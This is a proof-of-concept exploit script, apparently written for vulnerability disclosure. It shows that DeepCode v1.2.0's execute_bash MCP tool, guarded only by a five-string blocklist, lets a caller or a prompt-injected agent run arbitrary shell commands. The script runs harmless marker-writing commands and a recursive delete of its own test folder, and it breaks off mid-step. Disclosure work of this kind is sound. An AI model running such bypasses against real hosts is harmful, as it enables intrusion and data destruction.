#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 code-implementation MCP server execute_bash trivial
blocklist bypass leading to arbitrary command execution (dynamic exploitation)
================================================================================================================
CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
CWE-184: Incomplete List of Disallowed Inputs

Affected product: DeepCode v1.2.0 (HKUDS/DeepCode)
Affected components (code paths):
    - tools/code_implementation_server.py:767-865 (execute_bash, registered as
      an MCP tool via @mcp.tool at lines 766-767)
        The security check at lines 780-781 is only a lowercase substring
        containment match against 5 strings ["rm -rf", "sudo", "chmod 777",
        "mkfs", "dd if="] (any(dangerous in command.lower())); equivalent or
        variant commands (rm -r, rd /s, python -c, curl|bash, chmod 0777,
        env, etc.) are not in the blocklist (CWE-184).
        Lines 796-804 hand the unsanitized command verbatim to
        subprocess.run(command, shell=True, cwd=WORKSPACE_DIR,
        capture_output=True, text=True, timeout=timeout) — no escaping, no
        parameterization, no sandbox; the system shell interprets and
        executes it.
    - tools/code_implementation_server.py:48, 1513
        The server runs as FastMCP("code-implementation-server") with the
        default stdio transport; execute_bash is registered as an external
        MCP tool via @mcp.tool().
    - mcp_agent.config.yaml:59-67 (default code-implementation MCP server
      registration entry)
        The default configuration registers the stdio server with
        command: python, args: [tools/code_implementation_server.py],
        env PYTHONPATH=. — it connects and becomes available as soon as the
        Agent/workflow starts, with no disable switch.
    - workflows/code_implementation_workflow.py:468-478 (_initialize_mcp_agent)
        The code implementation workflow builds the MCP Agent with
        server_names=["code-implementation", "code-reference-indexer"] and
        attach_llm; during the implementation/verification stages the LLM can
        generate execute_bash tool calls (prompts/code_prompts.py:1223
        suggests using execute_bash for verification).

Vulnerability summary:
  DeepCode's code-implementation MCP server provides an execute_bash tool
  that runs shell commands. Its "security check" is nothing more than a
  lowercase substring blocklist of 5 strings, which any equivalent or variant
  command bypasses; the command string is then handed, unescaped and
  unparameterized and unsandboxed, straight to subprocess.run(shell=True) to
  be interpreted by cmd.exe / /bin/sh. Any entity able to invoke this MCP
  tool (a directly connected stdio MCP client, or a prompt-injection-driven
  Agent/LLM) can execute arbitrary operating-system commands with the
  privileges of the MCP server process — full shell capability restored.

Trigger conditions:
  1. The code-implementation MCP server can be invoked (registered by default
     in mcp_agent.config.yaml, starting with the Agent/workflow; it can also
     be reached directly by a stdio MCP client);
  2. The command string contains none of the 5 blocklist substrings
     (rm -rf / sudo / chmod 777 / mkfs / dd if=); equivalent or variant
     commands (rd /s /q, rm -r, python -c, curl|bash, etc.) pass the check;
  3. Platform adaptation: on a Windows host shell=True resolves to cmd.exe
     (%TEMP% and > syntax); on Linux/macOS it resolves to /bin/sh (this PoC
     switches command syntax automatically).
  No HTTP service, no LLM key, no Docker needed.

Impact:
  - Arbitrary OS commands execute with the privileges of the MCP server
    process (RCE): arbitrary file read/write/delete, downloading and running
    further payloads, persistence, and so on; equivalent destructive commands
    (e.g. rd /s /q ~= rm -rf) are entirely unconstrained by the blocklist.
  - The default deployment registers this server (no disable switch);
    combined with the unauthenticated backend and prompt injection, a full
    attack chain from external input to host command execution is possible.

Verification logic (dynamic exploitation: a real MCP tool call -> the target's
subprocess.run(shell=True) executes it -> a host marker file appears on disk):
  [PREREQ]  Dynamically discover the DeepCode runtime; dynamically read the
            package version 1.2.0 and the MCP SDK version; load the target
            server module; confirm the MCP tool list exposes execute_bash;
            confirm the default configuration registration entry; pin the
            working directory to a neutral temporary sandbox via
            set_workspace.
  [STEP 1]  Baseline: no marker before the attack; a benign command
            (echo baseline_ok) dispatched via MCP succeeds and produces no
            marker.
  [STEP 2]  Blocklist control: executing rm -rf test is blocked
            (status=error, command not executed), proving the filter exists.
  [STEP 3]  Attack: execute_bash runs
            echo POC_EXECUTED > "%TEMP%\poc_marker.txt"; the response has
            status=success and return_code=0, and the marker is created by
            the target shell with the correct content.
  [STEP 4]  Destructive-equivalent bypass: rd /s /q (the Windows equivalent
            of rm -rf) recursively deletes the neutral test directory and its
            file, proving the blocklist is bypassed by an equivalent command.
  [STEP 5]  Real MCP stdio protocol: launch tools/code_implementation_server.py
            as a subprocess and, with an MCP client, complete
            initialize -> list_tools -> set_workspace -> call_tool
            (execute_bash blocklist control + attack), proving the standard
            protocol path is affected too.
  [STEP 6]  Cleanup: delete the marker, the test directory and the sandbox;
            environment back to zero.

Test environment:
  - DeepCode v1.2.0 deployed runtime (Windows 10/11; Python 3.13 venv +
    MCP SDK 1.30)
  - If the current interpreter lacks the MCP dependency or the required
    APIs, the script auto-discovers the deployment venv interpreter and reruns
  - No server / no LLM / no Docker / no network needed

Usage:
  python PoC.py
  DEEPCODE_RUNTIME_DIR=<DeepCode runtime dir> python PoC.py
  DEEPCODE_DEPLOY_DIR=<deployment root> python PoC.py
"""

import asyncio
import importlib.metadata
import importlib.util
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import warnings
from pathlib import Path

warnings.filterwarnings("ignore")  # Suppress harmless pydantic_settings warnings

# Do not write .pyc files into the target source tree (keep the target directory pristine)
sys.dont_write_bytecode = True

# Force UTF-8 on the console so the Windows GBK console does not crash printing non-ASCII text
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

# Defense: if sys.path[0] is the current working directory (which may contain a
# same-named tools/ package), pop it first; the real target runtime path is
# inserted and verified precisely in prepare_sys_path().
try:
    if sys.path and (
        sys.path[0] == ""
        or os.path.abspath(sys.path[0] or ".") == os.path.abspath(os.getcwd())
    ):
        sys.path.pop(0)
except Exception:
    pass

NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0) if os.name == "nt" else 0
REEXEC_FLAG = "DEEPCODE_POC_REEXEC"

# ============ Neutral naming and fixed evidence ============
MARKER_NAME = "poc_marker.txt"
MARKER_CONTENT = "POC_EXECUTED"
MARKER = Path(tempfile.gettempdir()) / MARKER_NAME
MARKER_DISPLAY = "<TEMP>" + os.sep + MARKER_NAME

POC_DIR_NAME = "poc_dir"
POC_DIR = Path(tempfile.gettempdir()) / POC_DIR_NAME
POC_PAYLOAD_NAME = "poc_payload.txt"
POC_PAYLOAD_CONTENT = "POC_PAYLOAD"
POC_DIR_DISPLAY = "<TEMP>" + os.sep + POC_DIR_NAME

DESTRUCTIVE_LABEL = "rd /s /q" if os.name == "nt" else "rm -r"

# ANSI colors (consistent with the existing PoCs)
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0

# ============ Check item names per step (keeps the assertion count stable on failure branches) ============
PREFLIGHT_CHECKS = [
    "Dynamically discovered the DeepCode runtime directory (with the target MCP server and default config)",
    "Dynamically read the DeepCode package version == 1.2.0",
    "MCP SDK importable (version read via importlib.metadata)",
    "tools.code_implementation_server importable",
    "Target module loaded from the target runtime (same-named package shadowing excluded)",
    "FastMCP server identified as code-implementation-server",
    "MCP tool list exposes execute_bash",
    "Default mcp_agent.config.yaml registers the code-implementation server",
    "Loaded execute_bash uses the 5-entry weak substring blocklist (source anchor)",
    "Sandbox working directory created (neutral temp directory)",
    "set_workspace dispatched via MCP successfully (working directory pinned to the sandbox)",
]

BASELINE_CHECKS = [
    "Baseline: marker absent before the attack",
    "Baseline: benign command dispatched via MCP executes successfully (echo baseline_ok)",
    "Baseline: benign command produces no marker",
]

BLACKLIST_CHECKS = [
    "Blocklist control: rm -rf is blocked (status=error)",
    "Blocklist control: blocked command produces no marker",
]

ATTACK_CHECKS = [
    "Attack response status=success (execute_bash lets the command through)",
    "Attack response return_code=0",
    "Attack response echoes the injected command (shell redirection not rewritten)",
    "After the attack the marker was created by the target shell",
    "Marker content is POC_EXECUTED (the injected command really executed)",
    "Marker freshly created by this attack round (mtime later than the attack start)",
]

DESTRUCTIVE_CHECKS = [
    "Destructive-equivalent baseline: poc_dir and poc_payload.txt created",
    "Destructive equivalent: %s (rm -rf variant) not blocked by the blocklist (status=success)"
    % DESTRUCTIVE_LABEL,
    "Destructive equivalent: poc_dir recursively deleted (same effect as rm -rf)",
]

STDIO_CHECKS = [
    "stdio MCP handshake succeeded (serverInfo=code-implementation-server)",
    "stdio tool list exposes execute_bash",
    "stdio set_workspace succeeded (sandbox in effect)",
    "stdio blocklist control: rm -rf is blocked (status=error)",
    "stdio attack: echo redirection command returns success / return_code=0",
    "stdio path triggers command execution (marker on disk with correct content)",
]

CLEANUP_CHECKS = [
    "Test marker deleted",
    "Test directory poc_dir deleted",
    "Sandbox working directory deleted",
    "Environment back to zero (no test artifacts left)",
]


def safe(value):
    """Convert arbitrary text into a form that prints safely under the current stdout encoding."""
    text = str(value)
    encoding = getattr(sys.stdout, "encoding", None) or "utf-8"
    try:
        return text.encode(encoding, "replace").decode(encoding, "replace")
    except Exception:
        return text


def sanitize(text):
    """Replace local absolute paths (TEMP / HOME) with neutral placeholders to keep them out of the output."""
    text = str(text)
    replacements = [(str(MARKER.parent), "<TEMP>")]
    for env_name in ("USERPROFILE", "HOME"):
        value = os.environ.get(env_name)
        if value:
            replacements.append((value, "<HOME>"))
            replacements.append((value.replace("\\", "/"), "<HOME>"))
    for secret, placeholder in replacements:
        if secret:
            text = text.replace(secret, placeholder)
    return safe(text)


def brief(text, limit=150):
    """Compress a multi-line response into a one-line summary for check details (sanitize first, then truncate)."""
    sanitized = sanitize(text)
    lines = [line.strip() for line in sanitized.splitlines() if line.strip()]
    joined = " | ".join(lines)
    if len(joined) > limit:
        joined = joined[:limit] + "…"
    return safe(joined)


def check(name, condition, detail=""):
    """Record a single check result, printed as a colored [PASS] / [FAIL]."""
    global PASSED, FAILED
    name = safe(name)
    detail = safe(detail)
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def fail_all(names, detail="prerequisites not ready"):
    """Mark a whole group of check items as failed."""
    for name in names:
        check(name, False, detail)


def section(title):
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def banner():
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 80 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0")
    print("  code-implementation MCP server execute_bash weak blocklist bypass -> arbitrary command execution")
    print("  (dynamic exploitation PoC: MCP call_tool -> subprocess.run(shell=True))" + C["reset"])
    print(C["cyan"] + "=" * 80 + C["reset"])
    print()


def display_path(path):
    """Display a path in a neutral relative form to avoid exposing local absolute paths in the output."""
    if path is None:
        return "<not found>"
    try:
        parts = Path(path).resolve().parts
        if len(parts) >= 3:
            return str(Path(*parts[-3:]))
        return str(Path(path))
    except Exception:
        return str(path)


# ============================================================
# Target discovery (runtime / deployment venv / interpreter)
# ============================================================


def is_runtime_dir(path):
    """Return whether the directory is a DeepCode runtime root (contains the target MCP server and default config)."""
    try:
        path = Path(path)
        return (
            (path / "tools" / "code_implementation_server.py").is_file()
            and (path / "mcp_agent.config.yaml").is_file()
            and (path / "__init__.py").is_file()
        )
    except Exception:
        return False


def discover_runtime():
    """Discover the DeepCode runtime directory from env vars / cwd / the script location, walking upward."""
    candidates = []
    for env_name in ("DEEPCODE_RUNTIME_DIR", "DEEPCODE_RUNTIME", "APP_RUNTIME"):
        value = os.environ.get(env_name, "").strip()
        if value:
            candidates.append(Path(value))

    try:
        candidates.append(Path.cwd())
    except Exception:
        pass

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        candidates.append(base)
        candidates.append(base / "runtime" / "DeepCode-1.2.0")
        candidates.append(base / "deploy" / "runtime" / "DeepCode-1.2.0")
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy"
            / "runtime" / "DeepCode-1.2.0"
        )
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "DeepCode-1.2.0"
        )

    seen = set()
    for candidate in candidates:
        try:
            resolved = Path(candidate).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        if is_runtime_dir(resolved):
            return resolved
    return None


def discover_deploy_roots(runtime):
    """Collect candidate deployment root directories (containing .venv) to locate the deployment interpreter."""
    roots = []
    value = os.environ.get("DEEPCODE_DEPLOY_DIR", "").strip()
    if value:
        roots.append(Path(value))
    if runtime is not None:
        # <deploy>/runtime/DeepCode-1.2.0 -> <deploy>
        roots.append(Path(runtime).parent.parent)

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        roots.append(base)
        roots.append(base / "deploy")
        roots.append(base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy")

    seen = set()
    unique = []
    for root in roots:
        try:
            resolved = Path(root).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        unique.append(resolved)
    return unique


def venv_python_candidates(runtime):
    """Enumerate candidate interpreters: the current interpreter first, then the venv under each deployment directory."""
    candidates = [Path(sys.executable)]
    for root in discover_deploy_roots(runtime):
        candidates.append(root / ".venv" / "Scripts" / "python.exe")
        candidates.append(root / ".venv" / "bin" / "python")

    seen = set()
    unique = []
    for candidate in candidates:
        try:
            candidate = Path(candidate)
        except Exception:
            continue
        key = os.path.normcase(str(candidate))
        if key in seen:
            continue
        seen.add(key)
        unique.append(candidate)
    return unique


PROBE_CODE = (
    "import importlib.metadata as im;"
    "from mcp.server.fastmcp import FastMCP;"
    "assert hasattr(FastMCP,'call_tool') and hasattr(FastMCP,'list_tools');"
    "import mcp.client.stdio;"
    "print(im.version('mcp'))"
)


def can_use_target_mcp(python_path):
    """Probe whether an interpreter can import mcp and has the FastMCP APIs this PoC needs."""
    try:
        proc = subprocess.run(
            [str(python_path), "-c", PROBE_CODE],
            capture_output=True,
            timeout=90,
            creationflags=NO_WINDOW,
        )
        return proc.returncode == 0
    except Exception:
        return False


def find_venv_python(runtime):
    """Return the first interpreter path that satisfies the MCP dependency."""
    for candidate in venv_python_candidates(runtime):
        try:
            if candidate.is_file() and can_use_target_mcp(candidate):
                return candidate
        except Exception:
            continue
    return None


def ensure_interpreter():
    """Ensure the current interpreter has the MCP dependency; otherwise auto-switch to the deployment venv interpreter and rerun."""
    try:
        import mcp  # noqa: F401
        from mcp.server.fastmcp import FastMCP

        if not (hasattr(FastMCP, "call_tool") and hasattr(FastMCP, "list_tools")):
            raise RuntimeError("MCP SDK lacks FastMCP.call_tool/list_tools")
        import mcp.client.stdio  # noqa: F401

        return True, "the current interpreter satisfies the MCP dependency"
    except Exception as exc:
        import_error = "%s: %s" % (type(exc).__name__, exc)

    if os.environ.get(REEXEC_FLAG) == "1":
        return False, "the current interpreter lacks the MCP dependency (deployment venv already tried: %s)" % import_error

    runtime = discover_runtime()
    venv_python = find_venv_python(runtime)
    if not venv_python:
        return False, "no deployment venv interpreter satisfying the MCP dependency was found (%s)" % import_error

    print(
        f"{C['yellow']}  [INFO] the current interpreter lacks the MCP dependency; "
        f"auto-switching to the deployment venv interpreter and rerunning...{C['reset']}",
        flush=True,
    )
    env = os.environ.copy()
    env[REEXEC_FLAG] = "1"
    env["PYTHONIOENCODING"] = "utf-8"
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    try:
        # Note: do NOT add CREATE_NO_WINDOW here -- on Windows, when the parent's
        # stdout is redirected, handles inherited by a CREATE_NO_WINDOW child lose
        # their output; without the flag the child attaches to the parent console
        # and no new window pops up.
        proc = subprocess.run(
            [str(venv_python), os.path.abspath(__file__)] + sys.argv[1:],
            env=env,
        )
    except Exception as exc:
        return False, "interpreter switch failed: %s: %s" % (type(exc).__name__, exc)
    sys.exit(proc.returncode)


# ============================================================
# Target module loading and version / config reading
# ============================================================


def prepare_sys_path(runtime):
    """Put the target runtime at the front of sys.path and drop same-named copies that would shadow tools/."""
    runtime_text = str(Path(runtime).resolve())
    cleaned = []
    for entry in sys.path:
        try:
            absolute = os.path.abspath(entry) if entry else os.path.abspath(os.getcwd())
        except Exception:
            cleaned.append(entry)
            continue
        if os.path.normcase(absolute) == os.path.normcase(runtime_text):
            continue
        if os.path.isfile(
            os.path.join(absolute, "tools", "code_implementation_server.py")
        ):
            continue
        cleaned.append(entry)
    sys.path[:] = [runtime_text] + cleaned


def import_target_module():
    """Import the target runtime's tools.code_implementation_server module."""
    sys.modules.pop("tools.code_implementation_server", None)
    sys.modules.pop("tools", None)
    import tools.code_implementation_server as cis

    return cis


def read_package_version(runtime):
    """Dynamically import the target package __init__.py to read __version__; fall back to AST parsing."""
    init_path = Path(runtime) / "__init__.py"
    error = ""
    try:
        spec = importlib.util.spec_from_file_location(
            "deepcode_pkg_meta_poc", str(init_path)
        )
        if spec is None or spec.loader is None:
            raise RuntimeError("cannot create an import spec for the package entry")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        version = getattr(module, "__version__", None)
        if isinstance(version, str) and version:
            return version, "dynamic import of __init__.py"
    except Exception as exc:
        error = "%s: %s" % (type(exc).__name__, exc)

    try:
        import ast

        tree = ast.parse(init_path.read_text(encoding="utf-8", errors="replace"))
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for target in node.targets:
                    if isinstance(target, ast.Name) and target.id == "__version__":
                        value = ast.literal_eval(node.value)
                        if isinstance(value, str) and value:
                            return value, "AST parse of __init__.py (fallback)"
    except Exception:
        pass
    return None, error or "no __version__ read"


def config_server_entry(runtime):
    """Read the code-implementation registration entry from the default mcp_agent.config.yaml."""
    config_path = Path(runtime) / "mcp_agent.config.yaml"
    try:
        import yaml

        data = yaml.safe_load(
            config_path.read_text(encoding="utf-8", errors="replace")
        ) or {}
        servers = (data.get("mcp") or {}).get("servers") or {}
        entry = servers.get("code-implementation")
        return entry if isinstance(entry, dict) else None
    except Exception:
        return None


# ============================================================
# MCP call helpers / evidence / injection commands
# ============================================================


def content_text(result):
    """Extract call_tool result text, tolerating the return shapes of different MCP SDK versions.

    Known shapes:
      - mcp >= 1.24: tuple(content_list, structured_dict)
      - earlier versions: Sequence[ContentBlock] (list)
    Unwraps layer by layer and joins TextContent.text.
    """
    if isinstance(result, tuple):
        result = result[0]
    if isinstance(result, dict):
        for key in ("result", "text"):
            value = result.get(key)
            if isinstance(value, str) and value:
                return value
        return ""
    parts = []
    for item in result or []:
        if isinstance(item, (list, tuple)):
            parts.append(content_text(item))
            continue
        text = getattr(item, "text", None)
        if text is None and isinstance(item, dict):
            text = item.get("text")
            if text is None:
                text = item.get("result")
        if text:
            parts.append(str(text))
    return "\n".join(part for part in parts if part)


def mcp_result_text(result):
    """Extract the text of the CallToolResult returned by ClientSession.call_tool."""
    content = getattr(result, "content", None)
    if content is None and isinstance(result, (list, tuple)):
        content = result
    parts = []
    for item in content or []:
        text = getattr(item, "text", None)
        if text is None and isinstance(item, dict):
            text = item.get("text")
        if text:
            parts.append(str(text))
    return "\n".join(parts)


def parse_json(text):
    """Parse the JSON string returned by the tool; return an empty dict on failure."""
    try:
        data = json.loads(text)
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def inprocess_call(cis, tool_name, arguments):
    """Call the tool through the target server's FastMCP dispatch entry (same registry as the stdio server)."""
    return content_text(asyncio.run(cis.mcp.call_tool(tool_name, arguments)))


def mcp_tool_names(cis):
    """Read the registered tool name list of the target server."""
    return [tool.name for tool in asyncio.run(cis.mcp.list_tools())]


def remove_marker():
    """Delete the marker (used for the baseline and cleanup)."""
    try:
        MARKER.unlink()
    except FileNotFoundError:
        pass
    except Exception:
        pass


def read_marker():
    """Read the marker text content; return an empty string if missing or unreadable."""
    try:
        return MARKER.read_text(encoding="utf-8", errors="replace").strip()
    except Exception:
        return ""


def build_marker_command():
    """Build the injection command: write the fixed evidence to <TEMP> via shell redirection.

    Windows uses cmd syntax (%TEMP% is expanded by cmd.exe, so the command string
    contains no local absolute path); POSIX uses sh syntax and environment
    variables. This string goes verbatim into the target's
    subprocess.run(command, shell=True) and is interpreted by the system shell.
    """
    if os.name == "nt":
        return 'echo %s > "%%TEMP%%\\%s"' % (MARKER_CONTENT, MARKER_NAME)
    import shlex

    return "echo %s > %s" % (MARKER_CONTENT, shlex.quote(str(MARKER)))


def build_destructive_command():
    """Build the rm -rf equivalent destructive command (deletes the neutral test directory this PoC created itself)."""
    if os.name == "nt":
        return 'rd /s /q "%%TEMP%%\\%s"' % POC_DIR_NAME
    import shlex

    return "rm -r %s" % shlex.quote(str(POC_DIR))


async def _stdio_roundtrip_async(runtime, sandbox, marker_command):
    """Connect to the code-implementation server over the real MCP stdio protocol and run the attack.

    Launches a subprocess running the target tools/code_implementation_server.py
    and completes initialize -> list_tools -> set_workspace -> call_tool
    (blocklist control + attack). The subprocess interpreter is sys.executable
    (the current interpreter, which already satisfies the MCP dependency).
    """
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client

    env = os.environ.copy()
    env["PYTHONPATH"] = str(runtime) + os.pathsep + env.get("PYTHONPATH", "")
    env["PYTHONIOENCODING"] = "utf-8"
    env["PYTHONDONTWRITEBYTECODE"] = "1"

    params = StdioServerParameters(
        command=sys.executable,
        args=["tools/code_implementation_server.py"],
        cwd=str(runtime),
        env=env,
    )

    async with stdio_client(params) as (read_stream, write_stream):
        async with ClientSession(read_stream, write_stream) as session:
            init_result = await session.initialize()
            tools_result = await session.list_tools()
            ws_result = await session.call_tool(
                "set_workspace", {"workspace_path": str(sandbox)}
            )
            blocked_result = await session.call_tool(
                "execute_bash", {"command": "rm -rf test"}
            )
            attack_result = await session.call_tool(
                "execute_bash", {"command": marker_command}
            )
            return {
                "server_name": getattr(init_result.serverInfo, "name", None),
                "server_version": getattr(init_result.serverInfo, "version", None),
                "tools": [tool.name for tool in tools_result.tools],
                "ws_text": mcp_result_text(ws_result),
                "blocked_text": mcp_result_text(blocked_result),
                "attack_text": mcp_result_text(attack_result),
            }


# ============================================================
# Verification steps
# ============================================================


def run_preflight(state):
    section("[PREREQ] Environment, version, and target module checks")

    runtime = discover_runtime()
    state["runtime"] = runtime
    check(
        PREFLIGHT_CHECKS[0],
        runtime is not None,
        display_path(runtime) if runtime else "not found",
    )
    if runtime is None:
        fail_all(PREFLIGHT_CHECKS[1:], "target runtime not found")
        return

    # Record the generate-code directory state for a protective rollback during cleanup
    try:
        state["generate_code_preexisting"] = (
            Path(runtime) / "generate_code"
        ).exists()
    except Exception:
        state["generate_code_preexisting"] = True

    prepare_sys_path(runtime)

    version, source = read_package_version(runtime)
    check(
        PREFLIGHT_CHECKS[1],
        version == "1.2.0",
        "version=%s (%s)" % (version, source),
    )

    try:
        mcp_version = importlib.metadata.version("mcp")
    except Exception:
        mcp_version = None
    check(
        PREFLIGHT_CHECKS[2],
        bool(mcp_version),
        "mcp=%s" % mcp_version,
    )

    try:
        cis = import_target_module()
        import_ok, import_detail = True, "module loaded"
    except Exception as exc:
        cis = None
        import_ok = False
        import_detail = "%s: %s" % (type(exc).__name__, exc)
    state["cis"] = cis
    check(PREFLIGHT_CHECKS[3], import_ok, import_detail)
    if cis is None:
        fail_all(PREFLIGHT_CHECKS[4:], "target module not ready")
        return

    module_path = Path(cis.__file__).resolve()
    try:
        under_runtime = (
            runtime.resolve() == module_path
            or runtime.resolve() in module_path.parents
        )
    except Exception:
        under_runtime = False
    check(
        PREFLIGHT_CHECKS[4],
        under_runtime,
        "module path=...\\tools\\code_implementation_server.py",
    )

    app_name = getattr(cis.mcp, "name", None)
    check(
        PREFLIGHT_CHECKS[5],
        app_name == "code-implementation-server",
        "app.name=%r" % app_name,
    )

    try:
        tool_names = mcp_tool_names(cis)
        tools_ok = "execute_bash" in tool_names
        tools_detail = "tools=%r" % (tool_names,)
    except Exception as exc:
        tools_ok = False
        tools_detail = "%s: %s" % (type(exc).__name__, exc)
    check(PREFLIGHT_CHECKS[6], tools_ok, brief(tools_detail, limit=200))

    entry = config_server_entry(runtime) or {}
    command = str(entry.get("command", ""))
    args = [str(arg) for arg in (entry.get("args") or [])]
    env_map = entry.get("env") or {}
    config_ok = (
        bool(entry)
        and command.lower().split(".")[0].startswith("python")
        and any("code_implementation_server.py" in arg for arg in args)
        and str(env_map.get("PYTHONPATH", "")) == "."
    )
    check(
        PREFLIGHT_CHECKS[7],
        config_ok,
        "command=python, args=[tools/code_implementation_server.py], PYTHONPATH=.",
    )

    # Source anchor: confirm that what was loaded is exactly the known 5-entry weak
    # substring blocklist implementation (version verification only, not the basis
    # for the vulnerability verdict -- see the dynamic steps below for that)
    try:
        import inspect

        source_text = inspect.getsource(cis.execute_bash)
        blacklist_tokens = ["rm -rf", "sudo", "chmod 777", "mkfs", "dd if="]
        anchor_ok = (
            all(token in source_text for token in blacklist_tokens)
            and "command.lower()" in source_text
            and "shell=True" in source_text
        )
        anchor_detail = "5-entry substring blocklist + command.lower() + shell=True confirmed in the loaded code"
    except Exception as exc:
        anchor_ok = False
        anchor_detail = "%s: %s" % (type(exc).__name__, exc)
    check(PREFLIGHT_CHECKS[8], anchor_ok, anchor_detail)

    sandbox = Path(tempfile.mkdtemp(prefix="poc_ws_"))
    state["sandbox"] = sandbox
    check(
        PREFLIGHT_CHECKS[9],
        sandbox.is_dir(),
        "<TEMP>\\poc_ws_*",
    )

    ws_ok = False
    ws_detail = "sandbox not created"
    if sandbox.is_dir():
        try:
            ws_text = inprocess_call(
                cis, "set_workspace", {"workspace_path": str(sandbox)}
            )
            ws_data = parse_json(ws_text)
            ws_ok = ws_data.get("status") == "success"
            try:
                ws_ok = ws_ok and (
                    Path(ws_data.get("new_workspace", "")).resolve()
                    == sandbox.resolve()
                )
            except Exception:
                ws_ok = False
            ws_detail = brief(ws_text)
        except Exception as exc:
            ws_detail = "%s: %s" % (type(exc).__name__, exc)
    check(PREFLIGHT_CHECKS[10], ws_ok, ws_detail)

    state["ready"] = bool(cis is not None and sandbox.is_dir() and ws_ok)


def run_baseline(state):
    section("[STEP 1] Baseline: no marker before the attack; benign command via MCP works")
    cis = state.get("cis")
    if cis is None or not state.get("ready"):
        fail_all(BASELINE_CHECKS, "target module not ready")
        return

    remove_marker()
    check(BASELINE_CHECKS[0], not MARKER.exists(), MARKER_DISPLAY)

    try:
        text = inprocess_call(cis, "execute_bash", {"command": "echo baseline_ok"})
        data = parse_json(text)
        ok = (
            data.get("status") == "success"
            and data.get("return_code") == 0
            and "baseline_ok" in str(data.get("stdout", ""))
        )
        detail = brief(text)
    except Exception as exc:
        ok = False
        detail = "%s: %s" % (type(exc).__name__, exc)
    check(BASELINE_CHECKS[1], ok, detail)
    check(BASELINE_CHECKS[2], not MARKER.exists(), MARKER_DISPLAY)


def run_blacklist_control(state):
    section("[STEP 2] Blocklist control: rm -rf is blocked (proving the filter exists)")
    cis = state.get("cis")
    if cis is None or not state.get("ready"):
        fail_all(BLACKLIST_CHECKS, "target module not ready")
        return

    try:
        text = inprocess_call(cis, "execute_bash", {"command": "rm -rf test"})
        data = parse_json(text)
        blocked = (
            data.get("status") == "error"
            and "Dangerous command execution prohibited"
            in str(data.get("message", ""))
        )
        detail = brief(text)
    except Exception as exc:
        blocked = False
        detail = "%s: %s" % (type(exc).__name__, exc)
    check(BLACKLIST_CHECKS[0], blocked, detail)
    check(BLACKLIST_CHECKS[1], not MARKER.exists(), MARKER_DISPLAY)


def run_attack(state):
    section("[STEP 3] Attack: execute_bash runs a shell redirection writing the marker")
    cis = state.get("cis")
    if cis is None or not state.get("ready"):
        fail_all(ATTACK_CHECKS, "target module not ready")
        return

    remove_marker()
    command = build_marker_command()
    print("  injected command: %s" % command)

    started = time.time()
    try:
        text = inprocess_call(cis, "execute_bash", {"command": command})
        data = parse_json(text)
        call_error = ""
    except Exception as exc:
        text = ""
        data = {}
        call_error = "%s: %s" % (type(exc).__name__, exc)

    check(
        ATTACK_CHECKS[0],
        data.get("status") == "success",
        brief(text) if text else call_error,
    )
    check(
        ATTACK_CHECKS[1],
        data.get("return_code") == 0,
        "return_code=%r" % data.get("return_code"),
    )
    check(
        ATTACK_CHECKS[2],
        data.get("command") == command and ">" in command,
        brief("command=%r" % data.get("command"), limit=160),
    )

    exists = MARKER.exists()
    check(ATTACK_CHECKS[3], exists, MARKER_DISPLAY)

    content = read_marker() if exists else ""
    check(
        ATTACK_CHECKS[4],
        content == MARKER_CONTENT,
        "content=%r" % content,
    )

    mtime_ok = False
    if exists:
        try:
            mtime_ok = MARKER.stat().st_mtime >= started - 5
        except Exception:
            mtime_ok = False
    check(
        ATTACK_CHECKS[5],
        mtime_ok,
        "mtime compared against the attack start time",
    )


def run_destructive_bypass(state):
    section("[STEP 4] Destructive-equivalent bypass: %s (rm -rf variant) deletes the test directory" % DESTRUCTIVE_LABEL)
    cis = state.get("cis")
    if cis is None or not state.get("ready"):
        fail_all(DESTRUCTIVE_CHECKS, "target module not ready")
        return

    created = False
    try:
        if POC_DIR.exists():
            shutil.rmtree(str(POC_DIR), ignore_errors=True)
        POC_DIR.mkdir(parents=True, exist_ok=True)
        (POC_DIR / POC_PAYLOAD_NAME).write_text(POC_PAYLOAD_CONTENT, encoding="utf-8")
        created = POC_DIR.is_dir() and (POC_DIR / POC_PAYLOAD_NAME).is_file()
    except Exception:
        created = False
    check(
        DESTRUCTIVE_CHECKS[0],
        created,
        POC_DIR_DISPLAY + os.sep + POC_PAYLOAD_NAME,
    )

    command = build_destructive_command()
    print("  destructive-equivalent command: %s" % command)
    try:
        text = inprocess_call(cis, "execute_bash", {"command": command})
        data = parse_json(text)
        rd_ok = data.get("status") == "success" and data.get("return_code") == 0
        detail = brief(text)
    except Exception as exc:
        rd_ok = False
        detail = "%s: %s" % (type(exc).__name__, exc)
    check(DESTRUCTIVE_CHECKS[1], rd_ok, detail)

    check(
        DESTRUCTIVE_CHECKS[2],
